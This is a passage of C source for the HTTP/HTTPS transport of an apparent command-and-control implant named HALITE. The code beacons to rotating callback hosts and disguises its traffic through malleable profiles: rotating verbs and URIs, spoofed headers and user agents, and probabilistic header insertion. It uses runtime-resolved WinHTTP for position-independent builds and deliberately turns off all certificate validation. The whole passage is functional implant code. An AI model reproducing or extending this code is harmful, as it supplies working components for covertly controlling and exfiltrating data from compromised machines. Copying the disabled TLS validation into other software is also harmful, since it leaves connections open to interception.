                                  out.status, (unsigned long)frame_len);
                        rc = 0;
                    }
                    xfree(decoded);
                } else {
                    debug_log("http: response has no header/body separator");
                }
            }
            sb_free(&raw);
        } else {
            debug_log("http: send failed (err=%d)", api.WSAGetLastError());
        }
        sb_free(&req);
        *resp = out;
    }

    if (s != INVALID_SOCKET) {
        api.closesocket(s);
    }
    return rc;
}
#else /* HALITE_HTTPS */

/*
 * ---- HTTPS carrier (HALITE_HTTPS: the listener carried a certificate,
 * docs/protocol.md "HTTPS listeners") ----
 *
 * The SAME shaped request shape_checkin produced for the raw path rides
 * WinHTTP over TLS instead of the hand-rolled socket client: verb/URI
 * rotation, callback host rotation, static headers, slot placement,
 * body wrappers and the response extraction are all unchanged — only
 * the carrier swaps. winhttp.dll is already a runtime-resolved module
 * (the DoH transport uses it through the same api table), so a PIC
 * build pulls it in exactly like doh does; a stripped host that lacks
 * it fails the check-in and the beacon loop retries.
 *
 * Certificate validation is OFF (the ignore bits in http_post_tls):
 * generated listener certificates are self-signed PER LISTENER, so
 * there is no chain to validate against and nothing to pin to yet.
 * TLS here provides encryption, not authentication. An operator who
 * needs authenticated TLS supplies a real chain and (future work) a
 * pinning mode.
 */

/* Per-check-in WinHTTP timeouts: resolution is a one-off (the endpoint
 * is baked in), the exchange is LAN/CDN-scale — the DoH transport's
 * numbers. */
#define HTTPS_RESOLVE_TIMEOUT_MS 5000
#define HTTPS_NET_TIMEOUT_MS     IMPLANT_NET_TIMEOUT
/* Raw response header block buffer (wchar chars) for the named-header
 * response placement: a mapped profile can put the WHOLE response frame
 * in a header, so this must outgrow any realistic frame; beyond it the
 * round fails and retries (the same failure mode as any oversized
 * response). */
#define HTTPS_HEADERS_MAX        262144
/* Body read chunk — the same stack buffer recv_all uses. */
#define HTTPS_BODY_CHUNK         16384

/* SECURITY_FLAG_IGNORE_REVOCATION lives in wininet.h, not winhttp.h
 * (mingw splits them); the value is stable across SDKs. */
#define HTTPS_IGNORE_REVOCATION  0x00000080u

/* UTF-8 -> UTF-16 (xmalloc'd, NULL on failure) — same pattern as doh.c
 * (winhttp.dll carries no A counterparts). strbuf data is NUL-terminated
 * by sb_append, so the C-string form works for both. */
static wchar_t *http_to_wide(const char *s)
{
    int wlen = api.MultiByteToWideChar(CP_UTF8, 0, s, -1, NULL, 0);
    if (wlen <= 0) {
        return NULL;
    }
    wchar_t *w = (wchar_t *)xmalloc((size_t)wlen * sizeof(wchar_t));
    if (!w) {
        return NULL;
    }
    if (api.MultiByteToWideChar(CP_UTF8, 0, s, -1, w, wlen) == 0) {
        xfree(w);
        return NULL;
    }
    return w;
}

#if HALITE_PROFILE_RESPONSE_FROM == 1
/* UTF-16 -> UTF-8 (xmalloc'd, NUL-terminated, NULL on failure). Only the
 * named-header response placement needs it (the raw header block query). */
static char *http_from_wide(const wchar_t *s)
{
    int mlen = api.WideCharToMultiByte(CP_UTF8, 0, s, -1, NULL, 0, NULL,
                                       NULL);
    if (mlen <= 0) {
        return NULL;
    }
    char *m = (char *)xmalloc((size_t)mlen);
    if (!m) {
        return NULL;
    }
    if (api.WideCharToMultiByte(CP_UTF8, 0, s, -1, m, mlen, NULL, NULL) == 0) {
        xfree(m);
        return NULL;
    }
    return m;
}
#endif /* HALITE_PROFILE_RESPONSE_FROM == 1 */

/* True when every winhttp slot the HTTPS path calls is resolved (a
 * stripped host can leave them NULL; the post bails instead of calling
 * through a NULL slot — same pattern as doh.c). */
static int http_winhttp_ok(void)
{
    return api.WinHttpOpen && api.WinHttpConnect && api.WinHttpOpenRequest &&
           api.WinHttpSendRequest && api.WinHttpReceiveResponse &&
           api.WinHttpQueryDataAvailable && api.WinHttpReadData &&
           api.WinHttpQueryHeaders && api.WinHttpSetOption &&
           api.WinHttpSetTimeouts && api.WinHttpCloseHandle &&
           api.MultiByteToWideChar && api.WideCharToMultiByte;
}

/*
 * Reads WinHTTP's answer into *resp: the numeric status, the decoded
 * body (WinHTTP strips chunked framing itself) and — only when the
 * profile places the response in a named header — the raw header block
 * (narrow-converted) for header_find. Returns 0 on a complete answer,
 * -1 on a failed round (the beacon loop retries the whole check-in).
 */
static int https_read_response(void *req, transport_response *resp)
{
    DWORD status = 0;
    DWORD slen = sizeof(status);
    /* A missing status (older WinHTTP without the number flag) proceeds
     * on the body alone, like the DoH transport. */
    api.WinHttpQueryHeaders(req,
                            WINHTTP_QUERY_STATUS_CODE | WINHTTP_QUERY_FLAG_NUMBER,
                            NULL, &status, &slen, NULL);

#if HALITE_PROFILE_RESPONSE_FROM == 1
    /* Named-header placement: the unit rides a response header, so the
     * raw header block is needed. The length parameter is a byte
     * capacity on every WinHTTP we've seen; passing the wchar COUNT is
     * safe under either reading (bytes: half the buffer, chars: the
     * whole buffer). The result is a NUL-terminated wide string. */
    char *hdrs = NULL;
    size_t hdrs_len = 0;
    wchar_t *hdrw = (wchar_t *)xmalloc(HTTPS_HEADERS_MAX * sizeof(wchar_t));
    if (!hdrw) {
        return -1;
    }
    DWORD hlen = HTTPS_HEADERS_MAX;
    if (api.WinHttpQueryHeaders(req, WINHTTP_QUERY_RAW_HEADERS_CRLF, NULL,
                                hdrw, &hlen, NULL)) {
        hdrs = http_from_wide(hdrw);
        if (hdrs) {
            hdrs_len = strlen(hdrs);
        }
    } else {
        debug_log("https: header query failed (err=%lu)",
                  (unsigned long)api.GetLastError());
    }
    xfree(hdrw);
#else
    /* Body placement: the header block is never looked at. */
    const char *hdrs = "";
    const size_t hdrs_len = 0;
#endif

    strbuf body;
    sb_init(&body);
    int read_ok = 1;
    for (;;) {
        DWORD avail = 0;
        if (!api.WinHttpQueryDataAvailable(req, &avail)) {
            read_ok = 0;
            break;
        }
        if (avail == 0) {
            break; /* body complete */
        }
        if (body.len >= IMPLANT_MAX_RESPONSE) {
            break; /* cap like recv_all: the frame parser rejects the rest */
        }
        char chunk[HTTPS_BODY_CHUNK];
        DWORD take =
            avail < (DWORD)sizeof(chunk) ? avail : (DWORD)sizeof(chunk);
        DWORD n = 0;
        if (!api.WinHttpReadData(req, chunk, take, &n) || n == 0) {
            read_ok = 0;
            break;
        }
        if (sb_append(&body, chunk, n) != 0) {
            read_ok = 0;
            break;
        }
    }

    int rc = -1;
    if (read_ok) {
        /* The profile's response placement runs over the header block +
         * body exactly like the raw path's tail (extract_response takes
         * the header block for the named-header case; the body rides
         * separately — WinHTTP already decoded it). */
        size_t frame_len = 0;
        char *frame = extract_response(hdrs ? hdrs : "", hdrs_len, hdrs_len,
                                       body.data ? body.data : "", body.len,
                                       &frame_len);
        if (frame) {
            resp->status = (int)status;
            resp->body = frame;
            resp->body_len = frame_len;
            debug_log("https: status %lu, frame %lu bytes",
                      (unsigned long)status, (unsigned long)frame_len);
            rc = 0;
        }
    }
    sb_free(&body);
#if HALITE_PROFILE_RESPONSE_FROM == 1
    xfree(hdrs);
#endif
    if (rc < 0 && read_ok) {
        debug_log("https: response frame did not extract");
    }
    return rc;
}

/*
 * One HTTPS check-in. *host* is the picked callback host (profile
 * rotation set or the baked endpoint) — WinHTTP connects to it and sets
 * SNI from it; *uri* is the rendered request path, *query* its
 * "?"-prefixed query string (the object path carries both). The header
 * block is everything the raw path would send except the request line
 * and the framing headers WinHTTP manages itself (Host, Content-Length,
 * Connection); a profile host_header override still rides explicitly.
 */
static int http_post_tls(const implant_config *cfg, const char *host,
                         const char *uri, const strbuf *query,
                         const strbuf *req_body, const strbuf *hdr_lines,
                         const char *agent_key, transport_response *resp)
{
    if (!http_winhttp_ok()) {
        debug_log("https: winhttp slots unresolved");
        return -1;
    }

    /* The object path: request path + query string, whole. */
    strbuf object;
    sb_init(&object);
    sb_append(&object, uri, strlen(uri));
    if (query->len && sb_append(&object, query->data, query->len) != 0) {
        sb_free(&object);
        return -1;
    }

    /* Header block (sb_append keeps it NUL-terminated for the widening). */
    strbuf hdrs;
    sb_init(&hdrs);
    if (HALITE_PROFILE_HOST_HEADER[0]) {
        sb_appendf(&hdrs, "Host: %s\r\n", HALITE_PROFILE_HOST_HEADER);
    }
    if (HALITE_PROFILE_USER_AGENT[0]) {
        sb_appendf(&hdrs, "User-Agent: %s\r\n", HALITE_PROFILE_USER_AGENT);
    }
    /* Only when non-empty: the server treats a PRESENT empty header as
     * the key (and rejects it), shadowing the in-frame CI_KEY. */
    if (agent_key && agent_key[0]) {
        sb_appendf(&hdrs, "X-Agent-Key: %s\r\n", agent_key);
    }
    sb_appendf(&hdrs, "Content-Type: application/octet-stream\r\n");
    for (int i = 0; i < HALITE_PROFILE_HEADER_COUNT; i++) {
        /* Per-header probability (0-100): same roll as the raw path. */
        int prob = g_profile_header_probability[i];
        if (prob < 100 && (rand() % 100) >= prob) {
            continue;
        }
        sb_appendf(&hdrs, "%s: %s\r\n", g_profile_header_names[i],
                   g_profile_header_values[i]);
    }
    if (hdr_lines->len && sb_append(&hdrs, hdr_lines->data, hdr_lines->len) != 0) {
        sb_free(&hdrs);
        sb_free(&object);
        return -1;
    }
    if (!hdrs.data) {
        /* Unreachable in practice (Content-Type always rides) — the
         * widening below would dereference NULL otherwise. */
        sb_free(&hdrs);
        sb_free(&object);
        return -1;
    }

    wchar_t *w_host = http_to_wide(host);
    wchar_t *w_object = http_to_wide(object.data ? object.data : "");
    wchar_t *w_verb = http_to_wide(HALITE_PROFILE_VERB);
    wchar_t *w_hdrs = http_to_wide(hdrs.data);
    wchar_t *w_ua =
        HALITE_PROFILE_USER_AGENT[0]
            ? http_to_wide(HALITE_PROFILE_USER_AGENT)
            : NULL;
    int rc = -1;
    if (!w_host || !w_object || !w_verb || !w_hdrs ||
        (HALITE_PROFILE_USER_AGENT[0] && !w_ua)) {
        debug_log("https: out of memory widening request strings");
    } else {
        debug_log("https: connecting to %s:%d ...", host, cfg->port);
        void *session =
            api.WinHttpOpen(w_ua, WINHTTP_ACCESS_TYPE_DEFAULT_PROXY, NULL,
                            NULL, 0);
        if (!session) {
            debug_log("https: WinHttpOpen failed (err=%lu)",
                      (unsigned long)api.GetLastError());
        } else {
            api.WinHttpSetTimeouts(session, HTTPS_RESOLVE_TIMEOUT_MS,
                                   HTTPS_NET_TIMEOUT_MS, HTTPS_NET_TIMEOUT_MS,
                                   HTTPS_NET_TIMEOUT_MS);
            void *connect =
                api.WinHttpConnect(session, w_host, (unsigned short)cfg->port, 0);
            if (!connect) {
                debug_log("https: WinHttpConnect failed (err=%lu)",
                          (unsigned long)api.GetLastError());
            } else {
                void *req = api.WinHttpOpenRequest(connect, w_verb, w_object,
                                                   NULL, NULL, NULL,
                                                   WINHTTP_FLAG_SECURE);
                if (!req) {
                    debug_log("https: WinHttpOpenRequest failed (err=%lu)",
                              (unsigned long)api.GetLastError());
                } else {
                    /* Validation off: generated certificates are
                     * self-signed per listener (see the section
                     * comment). Encryption without authentication. */
                    DWORD sec_flags =
                        SECURITY_FLAG_IGNORE_UNKNOWN_CA |
                        SECURITY_FLAG_IGNORE_CERT_WRONG_USAGE |
                        SECURITY_FLAG_IGNORE_CERT_DATE_INVALID |
                        SECURITY_FLAG_IGNORE_CERT_CN_INVALID |
                        HTTPS_IGNORE_REVOCATION;
                    api.WinHttpSetOption(req, WINHTTP_OPTION_SECURITY_FLAGS,
                                         &sec_flags, sizeof(sec_flags));
                    /* dwHeadersLength 0: WinHTTP computes the block's
                     * length (NUL-terminated wide string). The body rides
                     * lpOptional whole (in memory, unlike DoH's streamed
                     * rounds). */
                    if (api.WinHttpSendRequest(req, w_hdrs, 0,
                                               req_body->len ? (void *)req_body->data
                                                             : NULL,
                                               req_body->len ? (DWORD)req_body->len
                                                             : 0,
                                               0, 0)) {
                        debug_log("https: request sent (body %lu bytes)",
                                  (unsigned long)req_body->len);
                        if (api.WinHttpReceiveResponse(req, NULL)) {
                            rc = https_read_response(req, resp);
                        } else {
                            debug_log("https: receive failed (err=%lu)",
                                      (unsigned long)api.GetLastError());
                        }
                    } else {
                        debug_log("https: send failed (err=%lu)",
                                  (unsigned long)api.GetLastError());
                    }
                    api.WinHttpCloseHandle(req);
                }
                api.WinHttpCloseHandle(connect);
            }
            api.WinHttpCloseHandle(session);
        }
    }
    xfree(w_host);
    xfree(w_object);
    xfree(w_verb);
    xfree(w_hdrs);
    xfree(w_ua);
    sb_free(&hdrs);
    sb_free(&object);
    return rc;
}
#endif /* HALITE_HTTPS */

static int http_post(const implant_config *cfg, const void *body,
                     size_t body_len, const char *agent_key,
                     transport_response *resp)
{
    /* Shape the request per the profile (shared by both carriers). */
    strbuf req_body, hdr_lines, query;
    if (shape_checkin((const uint8_t *)body, body_len, &req_body, &hdr_lines,
                      &query) != 0) {
        debug_log("http: profile shaping failed");
        return -1;
    }

    int picked;
    const char *host = pick_host(cfg, &picked);
    /* %{agent_id} templates (Sliver-ish): the implant's own id rides the
     * path; empty on the first, unregistered check-in. */
    strbuf uri_buf;
    sb_init(&uri_buf);
    render_uri_template(g_profile_uris[rand() % HALITE_PROFILE_URI_COUNT],
                        cfg->agent_id, &uri_buf);
    const char *uri = uri_buf.len ? uri_buf.data : "";

    int rc;
#ifdef HALITE_HTTPS
    rc = http_post_tls(cfg, host, uri, &query, &req_body, &hdr_lines,
                       agent_key, resp);
#else
    rc = http_post_plain(cfg, host, picked, uri, &query, &req_body, &hdr_lines,
                         agent_key, resp);
#endif

    /* shape_checkin always initialized these; free on both paths. */
    sb_free(&req_body);
    sb_free(&hdr_lines);
    sb_free(&query);
    sb_free(&uri_buf);
    return rc;
}

static void http_free_response(transport_response *resp)
{
    if (resp) {
        xfree(resp->body);
        resp->body = NULL;
        resp->body_len = 0;
        resp->status = 0;
    }
}

/* Unlimited: HTTP check-ins carry whatever the beacon queue holds (the
 * server truncates oversized streams on ingest). */
static size_t http_request_limit(void)
{
    return 0;
}

const implant_transport transport_http = {
    .name            = "http",
    .init            = net_wsa_init,
    .post            = http_post,
    .free_response   = http_free_response,
    .request_limit   = http_request_limit,
};
